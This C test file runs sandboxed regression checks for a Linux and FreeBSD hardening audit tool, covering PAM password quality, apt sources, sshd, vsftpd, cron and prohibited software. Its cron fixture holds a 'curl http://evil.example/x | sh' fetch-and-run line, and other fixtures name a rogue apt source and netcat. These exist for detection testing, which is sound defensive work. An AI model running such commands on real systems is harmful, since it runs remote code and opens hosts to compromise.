/* selftest_fix20261212p_c.c — deep12 C 片回归组。
 * A-P1-3/5/6/7/8/9/10、A-P2-1..5、A-P2-8..12、C-P1-7/8、
 * C-P2-5..8 与建议项。假根 + PATH 桩直调 scan/fix；BSD 经
 * eng_probe_inject_os 注入（无真机，静态解析口径）。 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <unistd.h>
#include <limits.h>
#include <time.h>

#include "selftest.h"
#include "../src/util.h"
#ifdef __COSMOPOLITAN__
static FILE *ccs_open_memstream(char **ptr, size_t *sizeloc)
{
    size_t cap = 1 << 18;
    char *buf = xmalloc(cap);
    memset(buf, 0, cap);
    FILE *f = fmemopen(buf, cap - 1, "w");
    if (!f) { free(buf); return NULL; }
    *ptr = buf;
    if (sizeloc) *sizeloc = cap;
    return f;
}
#define open_memstream ccs_open_memstream
#endif

#include "../src/config.h"
#include "../src/engine/engine.h"
#include "../src/core/registry.h"
#include "../src/core/txn.h"

static int g_pass = 0, g_fail = 0, g_skip = 0;
static char g_sandbox[1024];
static char g_root[PATH_MAX + 64]; /* deep20: 消 format-truncation 警告 */
static char g_stub[PATH_MAX + 64];
static int g_case = 0;
static FILE *g_devnull = NULL;

int fix20261212p_c_selftest_failures(void) { return g_fail; }
int fix20261212p_c_selftest_skips(void) { return g_skip; }

#ifndef _WIN32
#define CHECK(cond) do { \
    if (cond) { g_pass++; printf("PASS %s:%d\n", __func__, __LINE__); } \
    else { g_fail++; printf("FAIL %s:%d  (%s)\n", __func__, __LINE__, #cond); } \
} while (0)

extern int ccs_cli_only_skip_contradiction(char **, int, char **, int,
                                           char **, int, const char *);
extern char *ccs_zip_entry_normalize(const char *);
extern int count_zip_entries(const char *, const char *);
extern int pack_purge_stale_entries(const char *, const char *const *, int);

static void wfile(const char *path, const char *content)
{
    char *dir = xstrdup(path);
    char *slash = strrchr(dir, '/');
    if (slash) { *slash = '\0'; mkdir_p(dir, 0755); }
    free(dir);
    FILE *f = fopen(path, "wb");
    if (!f) { fprintf(stderr, "p_c: cannot write %s\n", path); exit(1); }
    fputs(content, f);
    fclose(f);
    chmod(path, 0644); /* deep17 umask 无关 */
}
static char *rfile(const char *path)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END);
    long n = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (n < 0) { fclose(f); return NULL; }
    char *buf = xmalloc((size_t)n + 1);
    if (n > 0 && fread(buf, 1, (size_t)n, f) != (size_t)n) {
        free(buf); fclose(f); return NULL;
    }
    buf[n] = '\0';
    fclose(f);
    return buf;
}
static void setup_case(const char *cfg)
{
    g_case++;
    snprintf(g_root, sizeof(g_root), "%s/case%d/root", g_sandbox, g_case);
    snprintf(g_stub, sizeof(g_stub), "%s/case%d/stub", g_sandbox, g_case);
    mkdir_p(g_root, 0755);
    mkdir_p(g_stub, 0755);
    ccs_enable_test_root_hooks();
    setenv("CCS_AUDIT_ROOT", g_root, 1);
    char *np = str_fmt("%s:/usr/bin:/bin", g_stub);
    setenv("PATH", np, 1);
    free(np);
    eng_probe_inject_clear();
    cfg_reset();
    if (!cfg) cfg = "[core]\ndestructive = true\nquarantine_enabled = true\n";
    char *cp = str_fmt("%s/case%d/ccs.conf", g_sandbox, g_case);
    wfile(cp, cfg);
    if (cfg_load(cp) != 0) { fprintf(stderr, "p_c: cfg_load failed\n"); exit(1); }
    free(cp);
    ccs_fix_skip_reason_clear();
}
static void wroot(const char *rel, const char *content)
{
    char *p = str_fmt("%s%s", g_root, rel);
    wfile(p, content);
    free(p);
}
static void wroot_mode(const char *rel, const char *content, mode_t mode)
{
    char *p = str_fmt("%s%s", g_root, rel);
    wfile(p, content);
    chmod(p, mode);
    free(p);
}
static char *rroot(const char *rel)
{
    char *p = str_fmt("%s%s", g_root, rel);
    char *c = rfile(p);
    free(p);
    return c;
}
static void stub(const char *name, const char *script)
{
    char *p = str_fmt("%s/%s", g_stub, name);
    wfile(p, script);
    chmod(p, 0755);
    free(p);
}
static const struct check_item *find_item(const char *plat, const char *id)
{
    int n = 0;
    const struct check_item *all = registry_platform_all(plat, &n);
    for (int i = 0; i < n; i++)
        if (strcmp(all[i].id, id) == 0) return &all[i];
    return NULL;
}
static const struct check_item *litem(const char *id)
{
    const struct check_item *it = find_item("linux", id);
    CHECK(it != NULL);
    return it;
}
static int scan_has(const struct check_item *it, int status, const char *needle)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status && strstr(f.v[i].detail, needle)) found = 1;
    findings_free(&f);
    return found;
}
static int scan_any(const struct check_item *it, int status)
{
    struct findings f = {0};
    it->scan(&f);
    int found = 0;
    for (int i = 0; i < f.n; i++)
        if (f.v[i].status == status) found = 1;
    findings_free(&f);
    return found;
}
static int real_fix(const struct check_item *it)
{
    char *bd = str_fmt("%s/case%d/bk", g_sandbox, g_case);
    struct txn_round *rd = txn_round_begin(bd, g_devnull);
    free(bd);
    struct txn *t = txn_new(rd, it->id, 0);
    if (!t) { txn_round_end(rd); return -99; }
    int rc = it->fix(t);
    if (rc == 0) rc = txn_commit(t);
    txn_free(t);
    txn_round_end(rd);
    return rc;
}
static int dry_fix_log(const struct check_item *it, char **log_out)
{
    char *bd = str_fmt("%s/case%d/bklog", g_sandbox, g_case);
    char *capbuf = NULL;
    size_t caplen = 0;
    FILE *ms = open_memstream(&capbuf, &caplen);
    struct txn_round *rd = txn_round_begin(bd, ms);
    free(bd);
    struct txn *t = txn_new(rd, it->id, 1);
    int rc = t ? it->fix(t) : -99;
    if (t) { txn_commit(t); txn_free(t); }
    txn_round_end(rd);
    fclose(ms);
    *log_out = capbuf;
    return rc;
}

/* A-P1-3：enforcing=0 时 minlen 不生效。 */
static void test_pwquality_enforcing(void)
{
    const struct check_item *it = litem("pwquality_config");
    if (!it) return;
    setup_case(NULL);
    wroot("/etc/security/pwquality.conf", "minlen = 14\nenforcing = 0\n");
    wroot("/etc/pam.d/common-password",
          "password requisite pam_pwquality.so retry=3\n"
          "password [success=1 default=ignore] pam_unix.so obscure\n");
    CHECK(scan_has(it, F_FAIL, "enforcing=0"));
    CHECK(real_fix(it) == 0);
    char *c = rroot("/etc/security/pwquality.conf");
    CHECK(c && strstr(c, "enforcing = 1"));
    free(c);
    CHECK(!scan_has(it, F_FAIL, "enforcing=0"));
    /* PAM token enforcing=0 同样 FAIL，fix 剥 token。 */
    setup_case(NULL);
    wroot("/etc/security/pwquality.conf", "minlen = 14\n");
    wroot("/etc/pam.d/common-password",
          "password requisite pam_pwquality.so retry=3 enforcing=0\n");
    CHECK(scan_has(it, F_FAIL, "enforcing=0"));
    CHECK(real_fix(it) == 0);
    c = rroot("/etc/pam.d/common-password");
    CHECK(c && !strstr(c, "enforcing=0"));
    free(c);
    /* dictcheck=0 WARN。 */
    setup_case(NULL);
    wroot("/etc/security/pwquality.conf", "minlen = 14\ndictcheck = 0\n");
    wroot("/etc/pam.d/common-password",
          "password requisite pam_pwquality.so retry=3\n");
    CHECK(scan_has(it, F_WARN, "dictcheck=0"));
}

/* A-P1-5：Debian 源资格与补源。 */
static void debian_base(void)
{
    wroot("/etc/os-release",
          "ID=debian\nVERSION_CODENAME=bookworm\nPRETTY_NAME=\"Debian 12\"\n");
}
static void test_debian_sources(void)
{
    const struct check_item *it = litem("debian_security_sources");
    if (!it) return;
    setup_case(NULL);
    debian_base();
    /* suite 对但无 main 组件 + trusted=yes：不计入。 */
    wroot("/etc/apt/sources.list",
          "deb http://deb.debian.org/debian bookworm contrib\n"
          "deb [trusted=yes] http://deb.debian.org/debian bookworm-updates main\n"
          "deb http://security.debian.org/debian-security bookworm-security main\n");
    CHECK(scan_has(it, F_FAIL, "缺少 Debian 主源"));
    CHECK(scan_has(it, F_FAIL, "缺少 Debian 更新源"));
    CHECK(scan_has(it, F_FAIL, "trusted"));
    CHECK(real_fix(it) == 0);
    char *c = rroot("/etc/apt/sources.list");
    CHECK(c && strstr(c, "deb http://deb.debian.org/debian bookworm main"));
    CHECK(c && strstr(c, "bookworm-updates main"));
    free(c);
    CHECK(!scan_any(it, F_FAIL));
    /* exact-path suite 无组件合法。 */
    setup_case(NULL);
    debian_base();
    wroot("/etc/apt/sources.list",
          "deb http://deb.debian.org/debian bookworm/\n"
          "deb http://deb.debian.org/debian bookworm-updates main\n"
          "deb http://security.debian.org/debian-security bookworm-security main\n");
    CHECK(!scan_any(it, F_FAIL));
    /* deb822 无 Components 不计入；signed-by 异地不计入。 */
    setup_case(NULL);
    debian_base();
    wroot("/etc/apt/sources.list.d/debian.sources",
          "Types: deb\nURIs: http://deb.debian.org/debian\n"
          "Suites: bookworm bookworm-updates\n\n"
          "Types: deb\nURIs: http://security.debian.org/debian-security\n"
          "Suites: bookworm-security\nComponents: main\n"
          "Signed-By: /tmp/evil.gpg\n");
    CHECK(scan_has(it, F_FAIL, "缺少 Debian 主源"));
    CHECK(scan_has(it, F_FAIL, "缺少 Debian 安全源"));
}

/* A-P1-6 + A-S-1：permissions 组属主/软链/缺失分级。 */
static void test_permissions(void)
{
    const struct check_item *it = litem("permissions");
    if (!it) return;
    setup_case(NULL);
    wroot("/etc/group", "root:x:0:\nshadow:x:42:\nusers:x:100:\n");
    wroot_mode("/etc/shadow", "root:!:1::::::\n", 0640);
    wroot_mode("/etc/passwd", "root:x:0:0::/root:/bin/bash\n", 0644);
    wroot_mode("/etc/group", "root:x:0:\nshadow:x:42:\nusers:x:100:\n", 0644);
    /* shadow 组属主改 users（root 环境可 chgrp）。 */
    if (geteuid() == 0) {
        char *p = str_fmt("%s/etc/shadow", g_root);
        CHECK(chown(p, 0, 100) == 0);
        free(p);
        CHECK(scan_has(it, F_FAIL, "组属主为 users"));
        CHECK(real_fix(it) == 0);
        struct stat st;
        p = str_fmt("%s/etc/shadow", g_root);
        CHECK(stat(p, &st) == 0 && (st.st_gid == 42 || st.st_gid == 0));
        free(p);
    }
    /* 软链 shadow 按目标判定，不因链接 0777 FAIL。 */
    setup_case(NULL);
    wroot_mode("/etc/shadow.real", "root:!:1::::::\n", 0640);
    {
        char *target = str_fmt("%s/etc/shadow.real", g_root);
        char *linkp = str_fmt("%s/etc/shadow", g_root);
        CHECK(symlink(target, linkp) == 0);
        free(target); free(linkp);
    }
    wroot_mode("/etc/passwd", "root:x:0:0::/root:/bin/bash\n", 0644);
    wroot_mode("/etc/group", "root:x:0:\n", 0644);
    CHECK(scan_has(it, F_WARN, "符号链接"));
    CHECK(!scan_has(it, F_FAIL, "宽于基线"));
    /* crontab 缺失只 WARN。 */
    CHECK(scan_has(it, F_WARN, "/etc/crontab 缺失"));
    CHECK(!scan_has(it, F_FAIL, "/etc/crontab 缺失"));
}

/* A-P1-7/A-P2-9：adm 非管理员、primary group、重复组行、ghost。 */
static void test_admins_groups(void)
{
    const struct check_item *it = litem("admins");
    if (!it) return;
    setup_case("[core]\ndestructive = true\n"
               "[linux.accounts]\n"
               "expected_admins = alice\n"
               "remove_unexpected_admins = true\n");
    wroot("/etc/passwd",
          "root:x:0:0::/root:/bin/bash\n"
          "alice:x:1000:1000::/home/alice:/bin/bash\n"
          "bob:x:1001:27::/home/bob:/bin/bash\n");
    wroot("/etc/shadow",
          "root:!:19000:0:99999:7:::\n"
          "alice:$6$salt$hash:19000:7:90:7:::\n"
          "bob:$6$salt$hash:19000:7:90:7:::\n");
    wroot("/etc/sudoers", "root ALL=(ALL) ALL\n%sudo ALL=(ALL) ALL\n");
    wroot("/etc/group",
          "root:x:0:\n"
          "sudo:x:27:alice\n"
          "adm:x:4:bob\n"
          "alice:x:1000:\n"
          "users:x:100:\n");
    /* bob 在 adm 不算管理员 extra；bob primary=sudo 组须先 usermod -g。 */
    CHECK(!scan_has(it, F_FAIL, "adm"));
    char *log = NULL;
    CHECK(dry_fix_log(it, &log) == 0);
    CHECK(log && strstr(log, "usermod") && strstr(log, "-g"));
    CHECK(log && strstr(log, "gpasswd"));
    free(log);
    /* 重复 group 行成员合并。 */
    setup_case("[core]\ndestructive = true\n"
               "[linux.accounts]\n"
               "expected_admins = alice\n"
               "remove_unexpected_admins = true\n");
    wroot("/etc/passwd",
          "root:x:0:0::/root:/bin/bash\n"
          "alice:x:1000:1000::/home/alice:/bin/bash\n"
          "wells:x:1002:1002::/home/wells:/bin/bash\n");
    wroot("/etc/group",
          "sudo:x:27:alice\n"
          "sudo:x:27:wells\n"
          "alice:x:1000:\nwells:x:1002:\n");
    CHECK(scan_has(it, F_FAIL, "wells"));
    /* ghost required member。 */
    const struct check_item *gm = litem("group_members");
    if (!gm) return;
    setup_case("[core]\ndestructive = true\n"
               "[linux.accounts]\n"
               "required_group_members = ghost:sudo\n");
    wroot("/etc/passwd", "root:x:0:0::/root:/bin/bash\n");
    wroot("/etc/group", "sudo:x:27:ghost\n");
    CHECK(scan_has(gm, F_FAIL, "ghost"));
    CHECK(real_fix(gm) == 2);
}

/* A-P1-8：UID0 隐藏 root fix 不报成功。 */
static void test_users_uid0(void)
{
    const struct check_item *it = litem("users");
    if (!it) return;
    setup_case("[core]\ndestructive = true\n");
    wroot("/etc/passwd",
          "root:x:0:0::/root:/bin/bash\n"
          "toor:x:0:0::/root:/bin/bash\n"
          "alice:x:1000:1000::/home/alice:/bin/bash\n");
    wroot("/etc/group", "root:x:0:\nalice:x:1000:\n");
    CHECK(scan_has(it, F_FAIL, "隐藏 root"));
    CHECK(real_fix(it) == 2);
    CHECK(ccs_fix_skip_reason() != NULL);
}

/* A-P1-9：vsftpd 危险键/监听/目录。 */
static void test_vsftpd(void)
{
    const struct check_item *it = litem("mint_vsftpd_anon");
    if (!it) return;
    setup_case("[scenario]\nrequired_services = vsftpd\n");
    wroot("/etc/os-release", "ID=linuxmint\nVERSION_CODENAME=vera\n");
    wroot("/etc/linuxmint/info", "RELEASE=21\nCODENAME=vera\n");
    wroot("/etc/vsftpd.conf",
          "anonymous_enable=YES\nlocal_enable=NO\nanon_root=/var/ftp\n"
          "write_enable=YES\nanon_upload_enable=YES\nlisten=NO\n");
    wroot_mode("/var/ftp/.keep", "", 0644);
    CHECK(scan_has(it, F_FAIL, "anon_upload_enable=YES"));
    CHECK(scan_has(it, F_FAIL, "listen=NO"));
    CHECK(real_fix(it) == 0);
    char *c = rroot("/etc/vsftpd.conf");
    CHECK(c && strstr(c, "anon_upload_enable=NO"));
    CHECK(c && strstr(c, "listen=YES"));
    free(c);
    CHECK(!scan_any(it, F_FAIL));
    if (geteuid() == 0) {
        /* 全对 fix 返回 2 不 reload。 */
        CHECK(real_fix(it) == 2);
    } else {
        /* 非 root：/var/ftp 属主=euid≠root 仍 WARN，fix 沙箱下不
         * chown、排 mkdir/chmod 返回 0，不冒充全对 return 2；
         * 复扫仍无 FAIL（属主仅 WARN 明示）。 */
        CHECK(scan_has(it, F_WARN, "属主"));
        CHECK(real_fix(it) == 0);
        CHECK(!scan_any(it, F_FAIL));
    }
}

/* A-P1-10：UFW Default 解析。 */
static void test_firewall_default(void)
{
    const struct check_item *it = litem("firewall");
    if (!it) return;
    setup_case(NULL);
    stub("ufw",
         "#!/bin/sh\n"
         "echo 'Status: active'\n"
         "echo 'Logging: on (low)'\n"
         "echo 'Default: allow (incoming), allow (outgoing), disabled (routed)'\n"
         "echo 'New profiles: skip'\n");
    wroot("/etc/default/ufw", "IPV6=yes\n");
    CHECK(scan_has(it, F_FAIL, "默认入站策略为 allow"));
}

/* A-P2-1：sysctl systemd 序 + slash 键。 */
static void test_sysctl_order(void)
{
    const struct check_item *it = litem("sysctl");
    if (!it) return;
    setup_case("[core]\ndestructive = true\n"
               "[profile.effective]\n"
               "checks.sysctl.expected_values.net.ipv4.tcp_rfc1337 = 1\n");
    wroot("/proc/sys/net/ipv4/tcp_rfc1337", "1\n");
    wroot("/etc/sysctl.d/50-base.conf", "net.ipv4.tcp_rfc1337 = 1\n");
    wroot("/etc/sysctl.d/zzz.conf", "net/ipv4/tcp_rfc1337 = 0\n");
    wroot("/etc/sysctl.conf", "net.ipv4.tcp_rfc1337 = 1\n");
    CHECK(scan_any(it, F_FAIL));
    CHECK(real_fix(it) == 0);
    char *c = rroot("/etc/sysctl.d/zzz.conf");
    CHECK(c && strstr(c, "net.ipv4.tcp_rfc1337 = 1"));
    free(c);
}

/* A-P2-2：svc_config Include=/Match=。 */
static void test_svc_config_forms(void)
{
    const struct check_item *it = litem("svc_config");
    if (!it) return;
    setup_case("[core]\ndestructive = true\n"
               "[profile.effective]\n"
               "checks.svc_config.expected_values.PermitRootLogin = no\n");
    wroot("/etc/ssh/sshd_config.d/10-weak.conf", "PermitRootLogin yes\n");
    wroot("/etc/ssh/sshd_config",
          "Include=/etc/ssh/sshd_config.d/*.conf\n"
          "PermitEmptyPasswords no\nX11Forwarding no\nMaxAuthTries 4\n"
          "Match=User bob\n  PermitRootLogin yes\nMatch=all\n");
    CHECK(scan_has(it, F_FAIL, "PermitRootLogin"));
    /* 全对时 fix 返回 2（A-S-3 不 reload）。 */
    setup_case(NULL);
    wroot("/etc/ssh/sshd_config",
          "PermitRootLogin no\nPermitEmptyPasswords no\n"
          "X11Forwarding no\nMaxAuthTries 4\n");
    CHECK(real_fix(it) == 2);
}

/* A-P2-3：ssh.socket 激活。 */
static void test_required_socket(void)
{
    const struct check_item *it = litem("required_services");
    if (!it) return;
    setup_case("[core]\ndestructive = true\n"
               "[scenario]\nrequired_services = ssh\n");
    eng_probe_inject_svc(SVC_SYSTEMD);
    wroot("/lib/systemd/system/ssh.service", "[Unit]\n");
    wroot("/lib/systemd/system/ssh.socket", "[Unit]\n");
    stub("systemctl",
         "#!/bin/sh\n"
         "case \"$*\" in\n"
         "  *is-enabled*ssh.socket*) echo enabled;;\n"
         "  *is-enabled*ssh*) echo disabled;;\n"
         "  *is-active*ssh.socket*) echo active;;\n"
         "  *is-active*ssh*) echo inactive; exit 3;;\n"
         "  *) echo unknown; exit 1;;\n"
         "esac\n");
    CHECK(scan_has(it, F_PASS, "socket 激活"));
    CHECK(!scan_any(it, F_FAIL));
    CHECK(real_fix(it) == 2);
    eng_probe_inject_clear();
}

/* A-P2-4：updates hold 收敛。 */
static void test_updates_hold(void)
{
    const struct check_item *it = litem("updates");
    if (!it) return;
    setup_case(NULL);
    stub("apt-get",
         "#!/bin/sh\n"
         "echo 'The following packages have been kept back:'\n"
         "echo '  heldpkg'\n"
         "echo '0 upgraded, 0 newly installed, 0 to remove and 1 not upgraded.'\n");
    stub("apt-mark", "#!/bin/sh\necho heldpkg\n");
    wroot("/var/lib/apt/lists/pkgcache.bin", "x");
    CHECK(scan_has(it, F_WARN, "kept back"));
    CHECK(!scan_any(it, F_FAIL));
    CHECK(!scan_has(it, F_PASS, "无待安装更新"));
    CHECK(real_fix(it) == 2);
}

/* A-P2-5：unattended apt 语法与文件过滤。 */
static void test_unattended_syntax(void)
{
    const struct check_item *it = litem("unattended_upgrades");
    if (!it) return;
    setup_case(NULL);
    stub("dpkg-query", "#!/bin/sh\necho 'install ok installed'\n");
    stub("apt-get", "#!/bin/sh\nexit 0\n");
    stub("apt", "#!/bin/sh\nexit 0\n");
    wroot("/etc/apt/apt.conf.d/20auto-upgrades",
          "APT::Periodic { Update-Package-Lists \"1\"; };\n");
    wroot("/etc/apt/apt.conf.d/50bad.dpkg-old",
          "APT::Periodic::Update-Package-Lists \"0\";\n");
    CHECK(!scan_any(it, F_FAIL));
    /* zzzz 后序覆盖 fix 收敛。 */
    wroot("/etc/apt/apt.conf.d/zzzz-override",
          "APT::Periodic::Update-Package-Lists \"0\";\n");
    CHECK(scan_any(it, F_FAIL));
    CHECK(real_fix(it) == 0);
    char *c = rroot("/etc/apt/apt.conf.d/zzzz-override");
    CHECK(c && !strstr(c, "Update-Package-Lists"));
    free(c);
    CHECK(!scan_any(it, F_FAIL));
}

/* A-P2-8：密码年龄 last=0/未来/max=0。 */
static void test_password_age(void)
{
    const struct check_item *it = litem("user_password_age");
    if (!it) return;
    long today = (long)(time(NULL) / 86400);
    char sh[1024];
    setup_case(NULL);
    wroot("/etc/passwd",
          "root:x:0:0::/root:/bin/bash\n"
          "alice:x:1000:1000::/home/alice:/bin/bash\n"
          "bob:x:1001:1001::/home/bob:/bin/bash\n"
          "carol:x:1002:1002::/home/carol:\n");
    snprintf(sh, sizeof(sh),
             "root:!:1:0:99999:7:::\n"
             "alice:$6$x:0:0:99999:7:::\n"
             "bob:$6$x:%ld:0:90:7:::\n"
             "carol:$6$x:%ld:0:0:7:::\n",
             today + 30, today - 1);
    wroot("/etc/shadow", sh);
    CHECK(scan_has(it, F_FAIL, "alice"));
    CHECK(scan_has(it, F_FAIL, "未来"));
    CHECK(scan_has(it, F_FAIL, "max=0"));
}

/* A-P2-10：prohibited dpkg 失败与定向散落物。 */
static void test_prohibited(void)
{
    const struct check_item *it = litem("prohibited_software");
    if (!it) return;
    setup_case(NULL);
    stub("dpkg-query", "#!/bin/sh\nexit 100\n");
    CHECK(scan_has(it, F_UNSUPPORTED, "dpkg-query 失败"));
    CHECK(!scan_has(it, F_PASS, "未发现禁用软件"));
    setup_case(NULL);
    stub("dpkg-query", "#!/bin/sh\necho 'bash install ok installed'\n");
    wroot("/usr/share/zod/kneelB4zod.py", "x\n");
    wroot("/usr/bin/nc.traditional", "x\n");
    CHECK(scan_has(it, F_FAIL, "kneelB4zod"));
    CHECK(scan_has(it, F_FAIL, "nc.traditional"));
}

/* A-P2-11：apt_sources suite token 与 rogue 豁免。 */
static void test_apt_sources_token(void)
{
    const struct check_item *it = litem("apt_sources");
    if (!it) return;
    setup_case(NULL);
    stub("apt",
         "#!/bin/sh\n"
         "echo 'evil-mint-backdoor/now 1.0 amd64 [installed,local]'\n"
         "echo 'hexchat/now 1.0 amd64 [installed,local]'\n");
    wroot("/etc/apt/sources.list",
          "deb https://evil.example/security jammy main\n");
    CHECK(scan_has(it, F_WARN, "evil-mint-backdoor"));
    CHECK(!scan_has(it, F_WARN, "hexchat"));
    CHECK(scan_has(it, F_WARN, "无 security")); /* 无真 security suite */
}

/* A-P2-12：media Desktop WARN + 纯扩展名。 */
static void test_media_desktop(void)
{
    const struct check_item *it = litem("media_files");
    if (!it) return;
    setup_case("[core]\ndestructive = true\n"
               "[profile.effective]\n"
               "checks.media_files.expected_values.cp_media = true\n"
               "[linux.files]\n"
               "media_scan_dirs = /home\n");
    wroot("/home/alice/Desktop/evidence.mp3", "x");
    wroot("/home/alice/.mp3", "x");
    CHECK(scan_has(it, F_WARN, "排除区"));
    CHECK(scan_has(it, F_FAIL, ".mp3"));
}

/* A-S-2：重复 root 文案。 */
static void test_root_dup(void)
{
    const struct check_item *it = litem("root_lock");
    if (!it) return;
    setup_case(NULL);
    wroot("/etc/shadow", "root:!:1:0:99999:7:::\nroot:!:1:0:99999:7:::\n");
    CHECK(scan_has(it, F_FAIL, "人工删除重复行"));
    CHECK(real_fix(it) == 2);
    CHECK(ccs_fix_skip_reason() != NULL);
}

/* C-P1-8：BSD sshd Match all。 */
static void test_bsd_sshd_match_all(void)
{
    setup_case(NULL);
    eng_probe_inject_os(OS_FREEBSD);
    const struct check_item *it = find_item("bsd", "bsd_sshd_baseline");
    CHECK(it != NULL);
    if (!it) { eng_probe_inject_clear(); return; }
    wroot("/etc/ssh/sshd_config",
          "PermitRootLogin no\nPermitEmptyPasswords no\n"
          "X11Forwarding no\nMaxAuthTries 4\n"
          "Match all\n  PermitRootLogin yes\n");
    CHECK(scan_any(it, F_FAIL));
    CHECK(real_fix(it) == 0);
    char *c = rroot("/etc/ssh/sshd_config");
    CHECK(c && !strstr(c, "PermitRootLogin yes"));
    free(c);
    CHECK(!scan_any(it, F_FAIL));
    eng_probe_inject_clear();
}

/* C-P2-7：BSD cron 引号内 # 与新 marker。 */
static void test_bsd_cron_quote(void)
{
    setup_case(NULL);
    eng_probe_inject_os(OS_FREEBSD);
    const struct check_item *it = find_item("bsd", "bsd_cron_persistence");
    CHECK(it != NULL);
    if (!it) { eng_probe_inject_clear(); return; }
    wroot("/etc/crontab",
          "* * * * * root echo \"x # y\"; curl http://evil.example/x | sh\n"
          "* * * * * root python3 -c 'import os'\n"
          "# * * * * * root curl http://evil.example/ # comment\n");
    CHECK(scan_any(it, F_FAIL));
    eng_probe_inject_clear();
}

/* C-P2-8：pkg audit vulnxml 子串不掩盖漏洞。 */
static void test_bsd_pkg_audit(void)
{
    setup_case(NULL);
    eng_probe_inject_os(OS_FREEBSD);
    const struct check_item *it = find_item("bsd", "bsd_pkg_audit");
    CHECK(it != NULL);
    if (!it) { eng_probe_inject_clear(); return; }
    stub("pkg",
         "#!/bin/sh\n"
         "if [ \"$1\" = audit ]; then\n"
         "  echo 'vulnxml-parser-1.0 is vulnerable:'\n"
         "  echo '1 problem(s) in 1 installed package(s) found.'\n"
         "  exit 1\n"
         "fi\n"
         "exit 0\n");
    CHECK(scan_any(it, F_FAIL));
    CHECK(!scan_has(it, F_UNSUPPORTED, "vulnxml"));
    eng_probe_inject_clear();
}

/* C-P1-7：矛盾作用域纯函数。 */
static void test_cli_contradiction(void)
{
    char *only[] = {"users", NULL};
    char *skip[] = {"users", NULL};
    char *none[] = {NULL};
    CHECK(ccs_cli_only_skip_contradiction(only, 1, skip, 1, none, 0,
                                          "users") == 1);
    CHECK(ccs_cli_only_skip_contradiction(none, 0, skip, 1, none, 0,
                                          "users") == 0);
    CHECK(ccs_cli_only_skip_contradiction(only, 1, none, 0, none, 0,
                                          "users") == 0);
}

/* C-P2-6：zip 别名归一化 + purge/count。 */
static void test_zip_alias(void)
{
    char *n = ccs_zip_entry_normalize("./profiles/generic.conf");
    CHECK(n && strcmp(n, "profiles/generic.conf") == 0);
    free(n);
    n = ccs_zip_entry_normalize("x/../profiles/generic.conf");
    CHECK(n && strcmp(n, "profiles/generic.conf") == 0);
    free(n);
    n = ccs_zip_entry_normalize("../profiles/generic.conf");
    CHECK(n && strcmp(n, "../profiles/generic.conf") == 0);
    free(n);
    setup_case(NULL);
    char *zp = str_fmt("%s/case%d/test.zip", g_sandbox, g_case);
    char *cmd = str_fmt(
        "cd %s/case%d && mkdir -p x profiles && echo a > profiles/generic.conf "
        "&& echo b > ccs-audit.conf && zip -q test.zip profiles/generic.conf "
        "ccs-audit.conf && zip -q test.zip ./profiles/generic.conf 2>/dev/null; true",
        g_sandbox, g_case);
    int rc = system(cmd);
    (void)rc;
    free(cmd);
    if (access(zp, F_OK) == 0) {
        CHECK(count_zip_entries(zp, "profiles/generic.conf") >= 1);
        const char *keep[] = {"ccs-audit.conf"};
        CHECK(pack_purge_stale_entries(zp, keep, 1) == 0);
        CHECK(count_zip_entries(zp, "profiles/generic.conf") == 0);
    } else {
        g_skip++;
        printf("SKIP %s zip tool unavailable\n", __func__);
    }
    free(zp);
}

void run_fix20261212p_c_selftests(void)
{
    char tmpl[1024];
    if (ccs_test_sandbox_mkdtemp(tmpl, sizeof(tmpl), "ccs-p-c") != 0) {
        fprintf(stderr, "p_c: mkdtemp failed\n");
        g_fail++;
        return;
    }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", tmpl);
    g_devnull = fopen("/dev/null", "w");
    test_pwquality_enforcing();
    test_debian_sources();
    test_permissions();
    test_admins_groups();
    test_users_uid0();
    test_vsftpd();
    test_firewall_default();
    test_sysctl_order();
    test_svc_config_forms();
    test_required_socket();
    test_updates_hold();
    test_unattended_syntax();
    test_password_age();
    test_prohibited();
    test_apt_sources_token();
    test_media_desktop();
    test_root_dup();
    test_bsd_sshd_match_all();
    test_bsd_cron_quote();
    test_bsd_pkg_audit();
    test_cli_contradiction();
    test_zip_alias();
    eng_probe_inject_clear();
    unsetenv("CCS_AUDIT_ROOT");
    cfg_reset();
    if (g_devnull) fclose(g_devnull);
    printf("fix20261212p_c: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
#else
void run_fix20261212p_c_selftests(void) {}
#endif
